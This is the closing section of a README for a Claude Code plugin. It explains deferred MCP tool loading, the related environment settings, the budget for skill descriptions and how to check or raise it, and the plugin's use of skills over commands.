Tool Search is **on by default**: MCP tool definitions are deferred and loaded on demand instead of consuming context at session start. Three things are worth knowing:

- **It silently switches off behind a proxy.** When `ANTHROPIC_BASE_URL` points at a non-first-party host - a `fleet-worker` on GLM via z.ai, or any LLM gateway - Claude Code loads every tool upfront, because most proxies don't forward `tool_reference` blocks. Set `ENABLE_TOOL_SEARCH=true` explicitly if yours does.
- **Threshold mode** - `ENABLE_TOOL_SEARCH=auto` loads tools upfront until their definitions reach 10% of the context window, then defers all of them.
- **Exempt what you use every turn** - `"alwaysLoad": true` on a server entry (or `"anthropic/alwaysLoad": true` in a tool's `_meta`) keeps it in context regardless.

Requires a model that supports `tool_reference` blocks: Sonnet 4.5, Haiku 4.5, Opus 4.5 and later. Docs: [Scale with MCP tool search](https://code.claude.com/docs/en/mcp#scale-with-mcp-tool-search).

### Skill Description Budget

With 90+ skills installed (this plugin alone ships 121), skill descriptions can overflow the listing budget. All skill names are always listed, but descriptions share a budget of **1% of the model context window, counted in characters**. On overflow, the least-used skills lose their descriptions first: Claude can still invoke them and explicit `/name` always works, but Claude is **less likely to pick one on its own**. Each skill's combined `description` + `when_to_use` is also truncated at **1,536 chars**, so trigger phrases belong at the front.

- **Check:** run `/doctor` for the listing's context cost and biggest contributors, and `/skill-doctor` for what each skill costs against how often it is used. `claude --debug` logs a warning when the listing is over budget. `/context` shows the listing's size after the budget is applied.
- **Fix:** demote or disable skills you don't use via `skillOverrides` in settings (`"on"` / `"name-only"` / `"user-invocable-only"` / `"off"` per skill, or `/skills` + `Space`). `skillOverrides` does not reach plugin skills, so this plugin's skills are managed via `/plugin` instead, or by enabling only the `cm-*` packs you need ([docs/PACKS.md](docs/PACKS.md)).
- **Or raise the budget:** `skillListingBudgetFraction` setting (e.g. `0.02`), `SLASH_COMMAND_TOOL_CHAR_BUDGET` env var for a fixed char count, or `skillListingMaxDescChars` for the per-skill cap.
- **Reading a listing:** a skill with no description is either over budget or set to `"name-only"`, and the listing looks the same for both. Check `skillOverrides` before blaming the budget.

### Skills Over Commands

Most functionality lives in skills rather than commands. Skills get slash-hint discovery via trigger keywords and load on-demand, reducing context overhead. Only session management (`/sync`, `/save`), git orchestration (`/git-ops`) and wave coordination (`/conduct`) remain as commands.

See [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) for the component model, and [docs/SKILL-CREATION-PROTOCOL.md](docs/SKILL-CREATION-PROTOCOL.md) for how to build a new skill.

## Resources

- [Claude Code Best Practices](https://www.anthropic.com/engineering/claude-code-best-practices) — Official Anthropic guide
- [Claude Code Plugins](https://claude.com/blog/claude-code-plugins) — Plugin system documentation
- [Effective Harnesses for Long-Running Agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents) — The pattern behind `/save`

---

*Extend Claude Code. Your way.*
